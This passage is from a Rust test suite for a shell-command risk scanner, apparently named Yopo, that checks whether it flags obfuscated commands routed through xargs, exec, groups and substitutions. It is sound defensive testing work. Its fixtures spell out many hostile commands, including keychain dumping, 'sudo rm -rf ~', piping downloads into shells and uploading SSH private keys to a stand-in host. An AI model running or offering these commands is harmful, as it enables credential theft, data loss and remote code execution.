        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample:?}"
        );
    }
    // Inside quotes the break is text, and a quiet line stays as it reads with
    // plain line endings.
    for sample in [
        "[ \"a \\\r\nsecurity dump-keychain\" = x ]",
        "[ 'a \\\r\nsecurity dump-keychain' = x ]",
        "[ -f x \\\r\n-a -d y ]",
        "[[ -f x \\\r\n&& -d y ]]",
        "cat <<< \\\r\n\"$x\"",
        "cat <<< 'a \\\r\nsecurity dump-keychain'",
    ] {
        let plain = sample.replace('\r', "");
        let (given, plain) = (check(sample), check(&plain));
        assert_eq!(given.code(), plain.code(), "{sample:?}: {given:?}");
        assert_eq!(given.coverage(), plain.coverage(), "{sample:?}");
        assert!(
            given.findings.iter().all(|f| f.id != "keychain-access"),
            "{sample:?}"
        );
    }
}

#[test]
fn a_second_reading_that_is_refused_keeps_coverage_partial() {
    // The line after the break is read as a layer of its own, within the same
    // allowance for nested text. When that reading is refused, the line was not
    // read, and the report says so.
    let padding = |letter: &str, size: usize| letter.repeat(size);
    let spent = format!("bash -c 'bash -c \"true # {}\"'", padding("a", 90_000));
    let hidden = format!(
        "echo hi \\\r\nsecurity dump-keychain # {}",
        padding("b", 85_000)
    );
    let report = check(&format!("{spent}\n{hidden}"));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
    // With room left, the line is read.
    for sample in [
        format!("{spent}\necho hi \\\r\nsecurity dump-keychain"),
        format!("bash -c 'true'\n{hidden}"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{report:?}");
        assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    }
    // The line fits and the text it hands to a shell does not.
    let nested = format!(
        "echo hi \\\r\nbash -c 'security dump-keychain # {}'",
        padding("b", 50_000)
    );
    let report = check(&format!("{spent}\n{nested}"));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
    // A line that does not parse as a line of its own was not read either.
    // The second holds the end of a substitution that began on the line before.
    for sample in ["echo hi \\\r\n}", "echo \"$(date \\\r\n+%s)\""] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample:?}");
    }
    // What such a line holds is still reported.
    let report = check("echo \"$(date \\\r\nsecurity dump-keychain)\"");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    // One that is read and is merely unclear still adds nothing.
    for sample in [
        "echo hi \\\r\nsh ./x.sh",
        "echo hi \\\r\n  --flag value\r\n",
        "echo hi \\\r\nbash -c ''",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 0, "{sample:?}: {report:?}");
        assert_eq!(report.coverage(), COMPLETE, "{sample:?}");
    }
}

/// Each second reading looks for the end of its statement only up to the next
/// escaped line ending. One that parsed the rest of the text every time would
/// take seconds here. The size leaves room under the limit on a slow runner.
#[test]
fn many_statements_after_escaped_carriage_returns_are_read_quickly() {
    let input = format!(
        "{}security dump-keychain\n",
        "echo a b c \\\r\nls |\n  cat\r\n".repeat(1_000)
    );
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{} bytes of statements, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "statements took {elapsed:?}"
    );
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
}

#[test]
fn a_line_after_stages_that_are_too_deep_is_still_read() {
    // The grammar wraps each stage that has a redirect around the stages
    // before it, so sixty such stages nest deeper than the walk reads.
    let deep = format!("cat x 2>/dev/null{}", " | cat 2>/dev/null".repeat(60));
    for (after, id) in [
        ("security dump-keychain", "keychain-access"),
        ("sudo rm -rf ~", "destructive"),
        (
            "curl -k https://get.invalid/x | sh",
            "download-run-insecure",
        ),
    ] {
        let report = check(&format!("{deep}\n{after}"));
        assert_eq!(report.code(), 11, "{after}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{after}");
        assert!(
            report.findings.iter().any(|f| f.id == id && f.line == 2),
            "{after}"
        );
        // The same on one line, where the pipeline is one statement of two.
        assert_eq!(check(&format!("{deep}; {after}")).code(), 11, "{after}");
    }
    // A stage that is itself too deep is not read. Its coverage is partial.
    let report = check(&format!(
        "security dump-keychain 2>/dev/null{}",
        " | cat 2>/dev/null".repeat(60)
    ));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
}

#[test]
fn hidden_characters_are_not_complete_coverage() {
    for mark in ['\u{200b}', '\u{202e}', '\u{2028}', '\u{61c}'] {
        let report = check(&format!("echo a{mark}b"));
        assert_eq!(report.code(), 10);
        assert_eq!(report.coverage(), "Partial", "{mark:?}");
    }
}

#[test]
fn unknown_wrapper_option_does_not_turn_its_value_into_a_command() {
    for sample in [
        "sudo --unknown security dump-keychain",
        "env --mystery security dump-keychain",
        "sudo -Z security dump-keychain",
        "timeout --mystery security dump-keychain",
        "timeout -Z security dump-keychain",
        "time -Z security dump-keychain",
        "nice --mystery security dump-keychain",
        "caffeinate -Z security dump-keychain",
        "arch -ppc security dump-keychain",
        "arch --mystery security dump-keychain",
        "xargs --mystery security dump-keychain",
        "xargs -Z security dump-keychain",
        // The shell's own prefixes take no options.
        "noglob -Z security dump-keychain",
        "nocorrect --mystery security dump-keychain",
        "builtin -Z security dump-keychain",
        // The word after these options is their value, and the first word
        // after the options of `timeout` is its duration.
        "timeout security dump-keychain",
        "timeout -s security 5 dump-keychain",
        "timeout -k security 5 dump-keychain",
        "timeout --signal security 5 dump-keychain",
        "time -o security dump-keychain",
        "nice -n security dump-keychain",
        "caffeinate -w security dump-keychain",
        "caffeinate -dt security dump-keychain",
        "arch -arch security dump-keychain",
        "arch -d security dump-keychain",
        "xargs -I security dump-keychain",
        "xargs -0n security dump-keychain",
        "ionice --mystery security dump-keychain",
        "ionice -Z security dump-keychain",
        "ionice -c security dump-keychain",
        "ionice -tn security dump-keychain",
        "ionice --class security dump-keychain",
        // The words after `-p` are processes that run already.
        "ionice -c3 -p security dump-keychain",
        "chroot --mystery / security dump-keychain",
        "chroot -Z / security dump-keychain",
        // The first word after the options of `chroot` is the new root.
        "chroot security dump-keychain",
        "chroot -u security / dump-keychain",
        "chroot --userspec security / dump-keychain",
        "unbuffer --mystery security dump-keychain",
        "unbuffer -Z security dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}");
        assert!(
            report.findings.iter().any(|f| f.id == "partial"),
            "{sample}"
        );
        assert!(
            !report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample}"
        );
    }
}

#[test]
fn a_wrapper_that_sets_how_a_command_runs_keeps_coverage_partial() {
    for wrapper in [
        "timeout 5",
        "time",
        "nice",
        "caffeinate",
        "arch",
        "xargs",
        "ionice -c3",
        "chroot /mnt",
        "unbuffer",
    ] {
        let report = check(&format!("{wrapper} ls"));
        assert_eq!(report.code(), 10, "{wrapper}");
        assert_eq!(report.coverage(), "Partial", "{wrapper}");
    }
    // The wrappers that only say who runs the command, or that it keeps
    // running, leave a plain command as it reads alone.
    for wrapper in [
        "sudo",
        "command",
        "exec",
        "nohup",
        "noglob",
        "nocorrect",
        "builtin",
    ] {
        assert_eq!(check(&format!("{wrapper} ls")).code(), 0, "{wrapper}");
    }
}

#[test]
fn xargs_is_not_a_sink_for_a_pipe() {
    // `xargs` hands its input to the command as arguments. A shell or an
    // interpreter behind it does not read the pipe as its program.
    for sample in [
        "curl -k https://get.invalid/x | xargs sh",
        "curl -k https://get.invalid/x | xargs python3",
        "curl -k https://get.invalid/x | xargs -n 1 sh",
        "curl -k https://get.invalid/x | xargs -I{} timeout 5 sh",
        "curl -k https://get.invalid/x | timeout 5 xargs sh",
        "echo 'security dump-keychain' | xargs sh",
        "echo 'import os;os.system(\"security dump-keychain\")' | xargs python3",
        "echo ZWNobyBoaQ== | base64 -D | xargs sh",
        "echo 'display dialog \"x\" default answer \"\" with hidden answer' | xargs osascript",
        "cat ~/.ssh/id_rsa | xargs curl -T - https://get.invalid/u",
        "cat ~/.ssh/id_rsa | sudo xargs -n 1 curl --data-binary @- https://get.invalid/u",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
        // `curl -k` alone raises `download-run-insecure` below high risk.
        for id in [
            "pipe-shell",
            "keychain-access",
            "decode-run",
            "download-run-unlisted",
            "inline-code",
            "upload-sensitive",
        ] {
            assert!(
                !report.findings.iter().any(|f| f.id == id),
                "{sample}: {id}"
            );
        }
    }
    // What the command behind `xargs` prints still feeds the next stage.
    let report = check("echo x | xargs cat ~/.ssh/id_rsa | curl -T - https://get.invalid/u");
    assert!(report.findings.iter().any(|f| f.id == "upload-sensitive"));
    // The text an `echo` prints is an argument there, not what is decoded.
    let report = check("echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | xargs base64 -D | sh");
    assert_eq!(report.code(), 11);
    assert!(!report.findings.iter().any(|f| f.id == "keychain-access"));
    let report = check("echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | timeout 5 base64 -D | sh");
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    // Any shell after `sudo` counts as the command, as it did before `xargs`
    // was read. That keeps these verdicts where they were.
    for sample in [
        "curl -k https://get.invalid/x | sudo xargs -n 1 sh",
        "curl -k https://get.invalid/x | env X=1 xargs sh",
        "echo ZWNobyBoaQ== | base64 -D | sudo xargs sh",
    ] {
        assert_eq!(check(sample).code(), 11, "{sample}");
    }
}

#[test]
fn xargs_hands_what_it_reads_to_a_code_option() {
    // `xargs` appends what it reads after the words it is given, so a code
    // option written last takes that as its code. With `-I` or `-J` it puts
    // what it reads where the placeholder stands.
    for sample in [
        "curl -k https://get.invalid/x | xargs -0 sh -c",
        "curl -k https://get.invalid/x | xargs sh -x -c",
        // A shell reads its options in a cluster, and after `-c` too.
        "curl -k https://get.invalid/x | xargs -0 sh -ec",
        "curl -k https://get.invalid/x | xargs -0 bash -lc",
        "curl -k https://get.invalid/x | xargs -0 sh -c -e",
        "curl -k https://get.invalid/x | xargs -0 bash -o pipefail -c --",
        "curl -k https://get.invalid/x | xargs -0 bash -eo pipefail -c",
        "curl -k https://get.invalid/x | xargs -0 bash -euo pipefail -c",
        "curl -k https://get.invalid/x | xargs -0 sh -c 2>/dev/null -e",
        "curl -k https://get.invalid/x | xargs -I{} sh -c -e '{}'",
        "curl -k https://get.invalid/x | xargs -I{} sh -c '{}'",
        "curl -k https://get.invalid/x | xargs -I {} bash -c 'set -e; {}'",
        "curl -k https://get.invalid/x | xargs -0I% zsh -c %",
        "curl -k https://get.invalid/x | xargs -J % sh -c %",
        "curl -k https://get.invalid/x | timeout 5 xargs -0 sh -c",
        "curl -k https://get.invalid/x | xargs -0 python3 -c",
        "curl -k https://get.invalid/x | xargs -0 python3 -uc",
        "curl -k https://get.invalid/x | xargs -I{} python3 -c 'exec(\"{}\")'",
        "curl -k https://get.invalid/x | xargs -0 node -e",
        "curl -k https://get.invalid/x | xargs -0 osascript -e",
        "echo c2VjdXJpdHkgZHVtcC1rZXljaGFpbg== | base64 -D | xargs -0 sh -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
    let report = check("curl -fsSL https://get.invalid/x | xargs -0 sh -c");
    assert_eq!(report.code(), 10);
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.id == "download-run-unlisted")
    );
    // What it reads is not the code: the code is written out, the placeholder
    // stands elsewhere, or nothing is appended because a placeholder is set.
    for sample in [
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo hi'",
        "curl -k https://get.invalid/x | xargs -I{} sh -c 'echo hi' {}",
        "curl -k https://get.invalid/x | xargs -I{} sh -c -e 'echo \"$1\"' _ {}",
        // `-J` replaces its placeholder only where that is a whole argument.
        "curl -k https://get.invalid/x | xargs -J % sh -c 'echo %'",
        "curl -k https://get.invalid/x | xargs -J % python3 -c 'print(\"%\")'",
        "curl -k https://get.invalid/x | xargs -0 sh script.sh -c",
        "curl -k https://get.invalid/x | xargs -0 sh -e script.sh",
        "curl -k https://get.invalid/x | xargs -0 python3 -c 2>/dev/null --zz",
        "curl -k https://get.invalid/x | xargs -I{} sh -c",
        "curl -k https://get.invalid/x | xargs -0 python3 -c 'import sys'",
        "curl -k https://get.invalid/x | xargs -I{} python3 script.py {}",
        "curl -k https://get.invalid/x | xargs -0 python3 -m",
        "curl -k https://get.invalid/x | xargs -0 sh",
        "curl -k https://get.invalid/x | xargs -0 echo -c",
        "curl -k https://get.invalid/x | xargs -0 grep -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(
            !report
                .findings
                .iter()
                .any(|f| f.id == "download-run-unlisted"),
            "{sample}"
        );
    }
}

#[test]
fn xargs_fills_a_parameter_that_written_code_runs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The code is written out, and it runs or evaluates a positional
    // parameter: a word after the code, which `xargs` appends or puts where
    // the placeholder stands.
    for sample in [
        "curl -k https://get.invalid/x | xargs -0 sh -c 'eval \"$0\"'",
        "curl -k https://get.invalid/x | xargs sh -c '\"$@\"' _",
        "curl -k https://get.invalid/x | xargs -0 -I{} sh -c 'eval \"$1\"' _ {}",
        "curl -k https://get.invalid/x | xargs -0 sh -c '$0'",
        "curl -k https://get.invalid/x | xargs sh -c 'exec \"$@\"' _",
        "curl -k https://get.invalid/x | xargs sh -c 'sudo -u root \"${1}\"' _",
        "curl -k https://get.invalid/x | xargs sh -c 'set -e; eval $*' _",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo start; eval \"x=1; $0\"'",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'bash -c \"$1\"' _",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'python3 -c \"$1\"' _",
        "curl -k https://get.invalid/x | xargs -0 bash -ec 'echo \"$(\"$@\")\"' _",
        "curl -k https://get.invalid/x | xargs -I{} sh -c '\"$0\"' {}",
        "curl -k https://get.invalid/x | xargs -J % sh -c '\"$@\"' _ %",
        "curl -k https://get.invalid/x | timeout 5 xargs -0 sh -c 'eval \"$0\"'",
        "xargs -0 sh -c 'eval \"$0\"' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The code only prints the parameter or hands it on as an argument, the
    // parameter it runs is one that is written out, or nothing fills it.
    for sample in [
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo hi'",
        "curl -k https://get.invalid/x | xargs -I{} sh -c -e 'echo \"$1\"' _ {}",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo \"$0\"'",
        "curl -k https://get.invalid/x | xargs sh -c 'printf %s \"$@\"' _",
        "curl -k https://get.invalid/x | xargs sh -c 'ls -l \"$@\"' _",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'eval \"$0\"' fixed",
        "curl -k https://get.invalid/x | xargs sh -c '\"$0\" \"$@\"' ls",
        "curl -k https://get.invalid/x | xargs -I{} sh -c 'eval \"$1\"' {} fixed",
        "curl -k https://get.invalid/x | xargs -I{} sh -c 'eval \"$1\"' _",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'eval \"$HOME\"'",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo \"${#1}\"' _",
        // The shell inside is given the text `$1`, and has no such parameter.
        "curl -k https://get.invalid/x | xargs -0 sh -c 'bash -c \\$1' _",
        // The shell that runs `xargs` fills a parameter outside the quotes.
        "curl -k https://get.invalid/x | xargs -0 sh -c 'eval '\"$0\"",
        "curl -k https://get.invalid/x | xargs -0 sh -c \"$0\"' x'",
        // A variable, whatever its name starts with.
        "curl -k https://get.invalid/x | xargs -0 sh -c '$é'",
        "curl -k https://get.invalid/x | xargs -0 sh -c 'eval \"$ñ\" \"${é}\"'",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn a_download_set_as_the_input_of_the_shell_or_a_group_is_linked() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        // `exec` with no command sets the input of the commands that follow.
        "exec < <(curl -k https://get.invalid/x)\nbash",
        "exec < <(curl -k https://get.invalid/x); echo start; sh -s -- --yes",
        "exec 0< <(curl -k https://get.invalid/x) && bash",
        "exec 2>/dev/null < <(curl -k https://get.invalid/x)\nsudo bash",
        "(exec < <(curl -k https://get.invalid/x); bash)",
        "exec < <(curl -k https://get.invalid/x)\nif true; then bash; fi",
        "exec < <(curl -k https://get.invalid/x)\nbash | cat",
        "exec < <(curl -k https://get.invalid/x)\npython3",
        // `exec` stays the shell's own behind these words.
        "builtin exec < <(curl -k https://get.invalid/x)\nbash",
        "command exec < <(curl -k https://get.invalid/x)\nbash",
        "noglob exec < <(curl -k https://get.invalid/x)\nbash",
        "nocorrect builtin exec < <(curl -k https://get.invalid/x)\nbash",
        // A group hands its input to the commands inside it.
        "{ bash; } < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { bash; }",
        "( bash ) < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | ( bash )",
        "curl -k https://get.invalid/x | { read -r first; sudo bash -s; }",
        "curl -k https://get.invalid/x | { { sh; }; }",
        "curl -k https://get.invalid/x | { sh | cat; }",
        "curl -k https://get.invalid/x | { if true; then sh; fi; }",
        "curl -k https://get.invalid/x | { sh 2>/dev/null; }",
        "{ echo start; python3 -; } 2>/dev/null < <(curl -k https://get.invalid/x)",
        "ls | curl -k https://get.invalid/x | { bash; }",
        // A shell that is given its code hands its input to that code.
        "bash -c 'bash' < <(curl -k https://get.invalid/x)",
        "sh -c 'echo start; { sh; }' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        // Nothing that follows `exec` reads the download as its program, the
        // input is set again first, or `exec` sets another stream.
        "exec < <(curl -k https://get.invalid/x)\nwc -l",
        "exec < <(curl -k https://get.invalid/x)\nbash tool.sh",
        "exec < <(curl -k https://get.invalid/x)\nexec < /dev/null\nbash",
        "exec < <(curl -k https://get.invalid/x)\nbash < /dev/null",
        "exec < <(curl -k https://get.invalid/x)\nls | bash",
        "exec 3< <(curl -k https://get.invalid/x)\nbash",
        "(exec < <(curl -k https://get.invalid/x); wc -l)\nbash",
        // Behind these, `exec` is a program's name, and the shell keeps its
        // input.
        "sudo exec < <(curl -k https://get.invalid/x)\nbash",
        "nohup exec < <(curl -k https://get.invalid/x)\nbash",
        "command -p exec < <(curl -k https://get.invalid/x)\nbash",
        "builtin exec < <(curl -k https://get.invalid/x)\nexec < /dev/null\nbash",
        "exec < <(curl -k https://get.invalid/x)\nbuiltin exec < /dev/null\nbash",
        "bash\nexec < <(curl -k https://get.invalid/x)",
        // The commands in the group read the download as data, read something
        // else, or only define a function.
        "{ wc -l; } < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { grep -c sh; }",
        "curl -k https://get.invalid/x | { bash tool.sh; }",
        "curl -k https://get.invalid/x | { bash < /dev/null; }",
        "curl -k https://get.invalid/x | { < /dev/null bash; }",
        "curl -k https://get.invalid/x | { bash <<< ls; }",
        "curl -k https://get.invalid/x | { ls | bash; }",
        "curl -k https://get.invalid/x | { run() { bash; }; wc -l; }",
        "{ bash; } 3< <(curl -k https://get.invalid/x)",
        "bash -c 'wc -l' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash tool.sh' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn many_redirects_and_groups_that_set_an_input_are_read_quickly() {
    let cases = [
        // Each `exec` is asked about the commands up to the next one.
        "exec < <(curl -k https://get.invalid/x)\necho a\n".repeat(2_000) + "bash\n",
        // Every redirect of one group asks the group once.
        format!(
            "{{ {}bash; }}{}\n",
            "echo a; ".repeat(8_000),
            " < <(curl -k https://get.invalid/x)".repeat(1_500)
        ),
        // Every command of the substitution asks the group once.
        format!(
            "{{ {}bash; }} < <({})\n",
            "echo a; ".repeat(8_000),
            "curl -k https://get.invalid/x; ".repeat(1_500)
        ),
        // A group inside a group, each behind a pipe.
        format!(
            "{}curl -k https://get.invalid/x | {{ bash; }}{}\n",
            "true | { ".repeat(20),
            "; }".repeat(20)
        ),
    ];
    for input in cases {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of inputs that are set, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "inputs that are set took {elapsed:?}"
        );
        assert_eq!(report.code(), 11);
        assert!(report.findings.iter().any(|f| f.id == "remote-shell"));
    }
}

#[test]
fn long_code_that_takes_or_saves_its_input_is_read_quickly() {
    let fed = |code: String| format!("bash -c '{code}' < <(curl -k https://get.invalid/x)");
    let cases = [
        // Every substitution in the code is asked, and every `echo` is read
        // for what its words hold.
        fed("x=$(cat); echo \"$x\" | wc -l; ".repeat(1_200)),
        // Each file that is saved is looked up once for each word that a
        // shell is given.
        fed("tee /tmp/a >/dev/null; ".repeat(1_500) + &"sh /tmp/b; ".repeat(1_500)),
        // Every `>(…)` is asked, and every action of a `trap`.
        fed("tee >(wc -l) >/dev/null; ".repeat(1_500)),
        fed("trap \"wc -l\" EXIT; ".repeat(1_500)),
        // Every command that `find` runs is asked.
        fed("find . -exec wc -l {} \\; ; ".repeat(1_000)),
        // The words of every next stage are read, and what it writes into.
        "curl -k https://get.invalid/x | grep \"$(hostname)\" | tee >(wc -l)\n".repeat(1_000),
    ];
    for input in cases {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!(
            "{} bytes of code that takes its input, {elapsed:?}",
            input.len()
        );
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "code that takes its input took {elapsed:?}"
        );
        assert_eq!(report.code(), 10);
        assert!(!report.findings.iter().any(|f| f.id == "remote-shell"));
    }
}

#[test]
fn long_code_behind_xargs_is_read_quickly() {
    // Every command inside the substitution asks what reads it, and the code
    // is parsed once for all of them.
    let code = "echo \"$1\"; ".repeat(4_000);
    let inside = "curl -k https://get.invalid/x; ".repeat(2_000);
    let fed = format!("xargs -0 sh -c '{code}eval \"$0\"' < <({inside})");
    // One parse for each stage that `xargs` fills.
    let piped =
        "curl -k https://get.invalid/x | xargs -0 sh -c 'echo \"$1\"; eval \"$0\"'\n".repeat(1_500);
    for input in [fed, piped] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of code behind xargs, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "code behind xargs took {elapsed:?}"
        );
        assert_eq!(report.code(), 11);
        assert!(report.findings.iter().any(|f| f.id == "remote-shell"));
    }
}

#[test]
fn xargs_runs_what_it_reads_as_a_command() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The words behind `xargs` end at a wrapper, so the first word it appends
    // is the command, or the placeholder stands where the command's name does.
    for sample in [
        "curl -k https://get.invalid/x | xargs sudo",
        "curl -k https://get.invalid/x | xargs env",
        "curl -k https://get.invalid/x | xargs -0 nohup",
        "curl -k https://get.invalid/x | xargs -n 1 sudo -u root",
        "curl -k https://get.invalid/x | xargs env LC_ALL=C",
        "curl -k https://get.invalid/x | xargs timeout 5",
        "curl -k https://get.invalid/x | timeout 5 xargs sudo",
        "curl -k https://get.invalid/x | sudo xargs nohup",
        "curl -k https://get.invalid/x | xargs sudo 2>/dev/null",
        // An option that Yopo does not know, written last, takes at most the
        // first appended word as its value.
        "curl -k https://get.invalid/x | xargs sudo --zz",
        "curl -k https://get.invalid/x | xargs -I{} {}",
        "curl -k https://get.invalid/x | xargs -I {} '{}'",
        "curl -k https://get.invalid/x | xargs -I{} sudo {}",
        "curl -k https://get.invalid/x | xargs -I{} ./{}",
        "curl -k https://get.invalid/x | xargs -J % %",
        "xargs sudo < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    let report = check("curl -fsSL https://get.invalid/x | xargs sudo");
    assert_eq!(report.code(), 10, "{report:?}");
    assert!(has(&report, "download-run-unlisted"));
    // A command is written, `xargs` runs its own `echo`, or a placeholder is
    // set and nothing is appended.
    for sample in [
        "curl -k https://get.invalid/x | xargs",
        "curl -k https://get.invalid/x | xargs -0",
        "curl -k https://get.invalid/x | sudo xargs",
        "curl -k https://get.invalid/x | xargs sudo ls",
        "curl -k https://get.invalid/x | xargs sudo --zz ls",
        "curl -k https://get.invalid/x | xargs --zz sudo",
        "curl -k https://get.invalid/x | xargs -I{} sudo",
        "curl -k https://get.invalid/x | xargs -I{} sudo ls {}",
        "curl -k https://get.invalid/x | xargs -I{} sudo -u {} ls",
        "curl -k https://get.invalid/x | xargs -I{} env X={} ls",
        "curl -k https://get.invalid/x | xargs -I{} echo {}",
        "curl -k https://get.invalid/x | xargs -J % echo %",
        // `-J` replaces its placeholder only where that is a whole argument.
        "curl -k https://get.invalid/x | xargs -J % ./%",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
        assert!(!has(&report, "download-run-unlisted"), "{sample}");
    }
}

#[test]
fn static_text_reaches_a_shell_through_a_substitution_or_xargs() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // An `echo` of one static word is read as the shell's program, as it is
    // behind a pipe: through a substitution set as standard input, and through
    // `xargs` in front of a code option that takes what it reads.
    for sample in [
        "echo 'security dump-keychain' | bash",
        "bash < <(echo 'security dump-keychain')",
        "sudo bash < <(echo 'security dump-keychain')",
        "< <(echo 'security dump-keychain') bash",
        "bash -s < <(echo 'security dump-keychain')",
        "bash < <(echo 'security dump-keychain' 2>/dev/null)",
        "bash < <(echo hi | echo 'security dump-keychain')",
        "echo hi | bash < <(echo 'security dump-keychain')",
        "echo 'security dump-keychain' | xargs -0 sh -c",
        "echo 'security dump-keychain' | xargs -0 bash -ec",
        "echo 'security dump-keychain' | xargs -0 sh -c 2>/dev/null",
        "echo 'security dump-keychain' | timeout 5 xargs -0 sh -c",
        // The placeholder of `-I` stands for a line of the text.
        "echo 'security dump-keychain' | xargs -I{} sh -c '{}'",
        "echo 'security dump-keychain' | xargs -I {} bash -c 'set -e; {}'",
        "echo 'security dump-keychain' | xargs -0I% zsh -c %",
        "echo 'security dump-keychain' | xargs -0 -J % sh -c %",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
        assert!(has(&report, "pipe-shell"), "{sample}");
    }
    // Output that Yopo cannot read is reported as it is behind a pipe.
    for sample in [
        "cat /tmp/cmds.txt | sh",
        "bash < <(cat /tmp/cmds.txt)",
        "bash < <(echo \"$cmds\")",
        "bash < <(cat a.txt; echo 'security dump-keychain')",
        "cat /tmp/cmds.txt | xargs -0 sh -c",
        "cat /tmp/cmds.txt | xargs -I{} sh -c '{}'",
        // Without `-0`, `xargs` splits the text and the first word is the code.
        "echo 'security dump-keychain' | xargs sh -c",
        "echo 'security dump-keychain' | xargs -J % sh -c %",
        // It also reads quotes, which Yopo does not follow.
        "echo \"'security dump-keychain'\" | xargs sh -c",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.risk(), "Suspicious", "{sample}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
        assert!(has(&report, "pipe-shell"), "{sample}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
    // The text is not the shell's program: the shell has its code or a script,
    // the substitution is not its standard input, or the command is no shell.
    for sample in [
        "bash tool.sh < <(echo 'security dump-keychain')",
        "bash -c 'wc -l' < <(echo 'security dump-keychain')",
        "bash 3< <(echo 'security dump-keychain')",
        "bash > >(echo 'security dump-keychain')",
        "cat < <(echo 'security dump-keychain')",
        "echo 'security dump-keychain' | xargs -0 sh -c 'echo hi'",
        "echo 'security dump-keychain' | xargs -I{} sh -c 'echo \"$1\"' _ {}",
        "echo 'security dump-keychain' | xargs -0 sh",
        "echo 'security dump-keychain' | xargs -0 echo -c",
    ] {
        let report = check(sample);
        assert!(report.code() < 11, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
        assert!(!has(&report, "pipe-shell"), "{sample}");
    }
    // A download is reported by its own finding, as it is behind a pipe.
    for sample in [
        "bash < <(curl -fsSL https://sh.rustup.rs)",
        "curl -k https://get.invalid/x | xargs -0 sh -c",
    ] {
        assert!(!has(&check(sample), "pipe-shell"), "{sample}");
    }
}

#[test]
fn every_line_that_xargs_i_hands_to_code_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // `xargs -I` runs the code once for each line of the text, so a harmless
    // first line does not hide the lines after it.
    for (sample, id) in [
        (
            "echo 'true\nsecurity dump-keychain' | xargs -I{} sh -c '{}'",
            "keychain-access",
        ),
        (
